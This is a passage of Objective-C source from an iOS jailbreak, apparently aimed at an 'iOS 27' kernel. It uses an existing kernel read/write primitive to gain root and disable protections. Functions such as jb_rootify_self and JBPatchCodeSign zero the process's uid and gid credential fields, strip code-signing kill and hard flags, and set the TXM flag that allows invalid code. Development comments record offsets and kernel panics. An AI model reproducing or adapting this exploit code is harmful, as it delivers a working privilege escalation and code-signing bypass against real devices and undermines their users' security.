                      @"kerncred.uid");
    if (status != KRWStatusOK) return status;
    status = JBRead32(kernCred + o->ucred_ruid, &kernRuid, logger,
                      @"kerncred.ruid");
    if (status != KRWStatusOK) return status;
    status = JBRead32(kernCred + o->ucred_svuid, &kernSvuid, logger,
                      @"kerncred.svuid");
    if (status != KRWStatusOK) return status;
    if (kernUid != 0 || kernRuid != 0 || kernSvuid != 0) {
        return JBFail([NSString stringWithFormat:
            @"kernel cred uid/ruid/svuid 0x%x/0x%x/0x%x is not root",
            kernUid, kernRuid, kernSvuid]);
    }

    /* cr_uid/cr_ruid/cr_svuid are one aligned qword. */
    status = JBWrite32(cred + o->ucred_uid, 0, logger, @"ucred.uid");
    if (status != KRWStatusOK) return status;
    status = JBWrite32(cred + o->ucred_ruid, 0, logger, @"ucred.ruid");
    if (status != KRWStatusOK) return status;
    status = JBWrite32(cred + o->ucred_svuid, 0, logger, @"ucred.svuid");
    if (status != KRWStatusOK) return status;
    /* cr_ngroups and cr_groups[0] are one aligned qword: 16 groups, gid 0. */
    status = JBWrite32(cred + o->ucred_ngroups, 16, logger, @"ucred.ngroups");
    if (status != KRWStatusOK) return status;
    status = JBWrite32(cred + o->ucred_groups, 0, logger, @"ucred.groups[0]");
    if (status != KRWStatusOK) return status;
    for (unsigned g = 1; g < 16; g++) {
        status = JBWrite32(cred + o->ucred_groups + 4u * g, 0, logger,
            [NSString stringWithFormat:@"ucred.groups[%u]", g]);
        if (status != KRWStatusOK) return status;
    }
    status = JBWrite32(cred + o->ucred_rgid, 0, logger, @"ucred.rgid");
    if (status != KRWStatusOK) return status;
    status = JBWrite32(cred + o->ucred_svgid, 0, logger, @"ucred.svgid");
    if (status != KRWStatusOK) return status;
    /* The MAC label is left untouched: slot 0 only matters with the
     * launchd hook running, and a wrong label offset wrote kernel .data
     * on 24B119 and panicked. */
    JBLog(logger, @"JB CRED cred=0x%016llx kerncred=0x%016llx",
        cred, kernCred);
    return KRWStatusOK;
}

static int JBPatchCodeSign(uint64_t selfProcRO, uint64_t selfTask,
                           uint64_t selfMap, uint64_t selfPmap,
                           jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint64_t raw = 0;

    uint32_t csflags = 0;
    int status = JBRead32(selfProcRO + o->proc_ro_csflags, &csflags, logger,
                          @"proc_ro.csflags");
    if (status != KRWStatusOK) return status;
    /* Semantic guard: a side-loaded app is signed and non-platform, so
     * CS_VALID and at least one enforcement bit must be visible at this
     * offset. On 24B119 a wrong offset would have failed this check. */
    if (!(csflags & 0x00000001u) ||
        !(csflags & (JB_CS_HARD | JB_CS_KILL | 0x00000400u /*CS_RESTRICT*/ |
                     0x00000800u /*CS_ENFORCEMENT*/ | 0x00000200u))) {
        return JBFail([NSString stringWithFormat:
            @"proc_ro.csflags 0x%08x does not look like csflags", csflags]);
    }
    uint32_t patched = (csflags & ~(JB_CS_KILL | JB_CS_HARD)) | JB_CS_DEBUGGED;
    if (patched != csflags) {
        status = JBWrite32(selfProcRO + o->proc_ro_csflags, patched, logger,
                           @"proc_ro.csflags");
        if (status != KRWStatusOK) return status;
    }
    JBLog(logger, @"JB CSFLAGS 0x%08x -> 0x%08x", csflags, patched);

    /* task_can_transfer_memory_ownership lets the process adopt JIT and
     * memory ownership semantics the root profile expects. */
    status = JBWrite8(selfTask + o->task_transfer_own, 1, logger,
                      @"task.transfer_ownership");
    if (status != KRWStatusOK) return status;

    /* vm_map flags: stop switch_protect, allow debugged invalid pages. */
    uint32_t mapFlags = 0;
    status = JBRead32(selfMap + o->vm_map_flags, &mapFlags, logger,
                      @"vm_map.flags");
    if (status != KRWStatusOK) return status;
    uint32_t patchedMapFlags = mapFlags;
    patchedMapFlags &= ~(1u << JB_VMFLAG_SWITCH_PROTECT);
    patchedMapFlags |= (1u << JB_VMFLAG_CS_DEBUGGED);
    if (patchedMapFlags != mapFlags) {
        status = JBWrite32(selfMap + o->vm_map_flags, patchedMapFlags, logger,
                           @"vm_map.flags");
        if (status != KRWStatusOK) return status;
    }
    JBLog(logger, @"JB MAPFLAGS 0x%08x -> 0x%08x", mapFlags, patchedMapFlags);

    /* pmap_cs: mark this pmap's TXM address space as allowing invalid code. */
    status = JBRead64(selfPmap + o->pmap_txm_space, &raw, logger,
                      @"pmap.txm_address_space");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"pmap TXM space was invalid");
    if (!JBIsHeapOrStaticPointer(raw)) {
        return JBFail([NSString stringWithFormat:
            @"pmap TXM space 0x%016llx is not a heap pointer", raw]);
    }
    uint8_t allowInvalid = 0xff;
    status = JBRead8(raw + o->txm_allow_invalid, &allowInvalid, logger,
                     @"TXM.allowsInvalidCode");
    if (status != KRWStatusOK) return status;
    if (allowInvalid > 1) {
        return JBFail([NSString stringWithFormat:
            @"TXM.allowsInvalidCode read 0x%02x, offset is wrong",
            allowInvalid]);
    }
    status = JBWrite8(raw + o->txm_allow_invalid, 1, logger,
                      @"TXM.allowsInvalidCode");
    if (status != KRWStatusOK) return status;
    JBLog(logger, @"JB TXM space=0x%016llx allowsInvalidCode=1", raw);

    return KRWStatusOK;
}

int jb_rootify_self(jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    if (!krw_is_ready()) {
        return JBFail(@"KRW is not initialized");
    }
    KRWInfo info = krw_info();
    if (!info.kernelSlide) {
        return JBFail(@"kernel slide is not resolved");
    }
    uint64_t allproc = 0, kernProc = 0;
    uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
    uint64_t selfProc = 0;
    JBLog(logger, @"JB BEGIN slide=0x%016llx", info.kernelSlide);
    JBLog(logger, @"JB PRE getuid=%d getpid=%d", (int)getuid(),
        (int)getpid());

    int status = KRWStatusOK;
    BOOL bulkSessionOpen = NO;
    /* The bulk session's 14 boots of garbage-parking panics were traced to
     * the zero-cluster DMA junk canonicalizing into fake kernel pointers -
     * fixed by the strict VA check and the zero-cluster slot removal, not
     * by the session itself.  The sealed path now needs a 77 s ANE carrier
     * stall per read under strain, so the read-only phase runs on the bulk
     * session again (milliseconds per read).  The repair and idle-restore
     * guards from the sealed era remain active. */
    /* Phase the exposure: the allproc table resolution reads LIST HEADS -
     * if the kernel's statistics aggregation ever fires its live path while
     * a list head is the retarget window, the write corrupts allproc
     * system-wide (the 223915 PAC panic in xpcproxy's spawn path).  Resolve
     * the table and the root-cred source on sealed reads, then open the
     * bulk session only for the self-proc walk, whose windows are heap proc
     * structs - writable, low-value targets. */
    /* Primary: the SMR pid-hash walk with lara-f2's signed descriptor
     * (0xb3f02e8) - O(1), three to five reads, no list-head windows.  The
     * earlier "constants absent from the kernel binary" conclusion was
     * wrong: the fmix32 constants live in XNU source, not machine code.
     * Fallback: the static allproc candidate table on sealed reads. */
    /* The bulk session opens FIRST: every sealed read costs ~9 ANE loads
     * (retarget + carrier + 6-lane restore) and ~12 reads exhaust half the
     * ~450-load budget before the walk starts.  The bulk path costs 3-4
     * loads per read.  The kernel-state targets (the pid-hash descriptor,
     * the hash table, list heads) are protected by the fresh-tick freeze
     * (refreshed before every copyout), which suppresses the statistics
     * write path that corrupted them in the 082401/084432/223915 panics. */
    if (krw_kread_bulk_session_begin() == KRWStatusOK) {
        bulkSessionOpen = YES;
    } else {
        JBLog(logger, @"JB BULK session unavailable, falling back to sealed reads");
    }
    /* The pid-hash walk stays gated: its relay windows over the kernel's
     * own pid-hash state collide with the maintenance refresh regardless
     * of the freeze strategy (the 082401/084432/131330 panics).  The
     * allproc path never touches that state. */
    uint64_t pidHashRoot = 0;
    if (getenv("TERMINUS_RUN_PIDHASH") != NULL) {
        status = JBFindSelfViaPidHash(info.kernelSlide, &selfProc,
                                      &pidHashRoot, logger);
    } else {
        status = JBFail(@"pid-hash walk disabled (TERMINUS_RUN_PIDHASH)");
    }
    if (status == KRWStatusOK) {
        kernProc = pidHashRoot;
    } else {
        status = JBResolveAllProc(info.kernelSlide, &allproc, logger);
        if (status == KRWStatusOK) {
            status = JBFindRootCredSource(allproc, &kernProc, logger);
        }
        if (status == KRWStatusOK) {
            status = JBFindSelfProc(allproc, &selfProc, bulkSessionOpen,
                                    logger);
        }
    }
    if (status == KRWStatusOK) {
        status = JBResolveObjects(selfProc, &procRO, &task, &map, &pmap,
                                  logger);
    }
    if (bulkSessionOpen) {
        krw_kread_bulk_session_end();
        bulkSessionOpen = NO;
    }
    if (status != KRWStatusOK) return status;
    if (!kernProc) {
        return JBFail(@"root-credential source was not located");
    }

    status = JBRootCredential(kernProc, procRO, logger);
    if (status != KRWStatusOK) return status;

    status = JBPatchCodeSign(procRO, task, map, pmap, logger);
    if (status != KRWStatusOK) return status;

    uid_t uid = getuid();
    JBLog(logger, @"JB POST getuid=%d", (int)uid);
    if (uid != 0) {
        return JBFail([NSString stringWithFormat:
            @"getuid() still %d after credential patch", (int)uid]);
    }
    return KRWStatusOK;
}

NSString *jb_last_error(void)
{
    return gJBError;
}
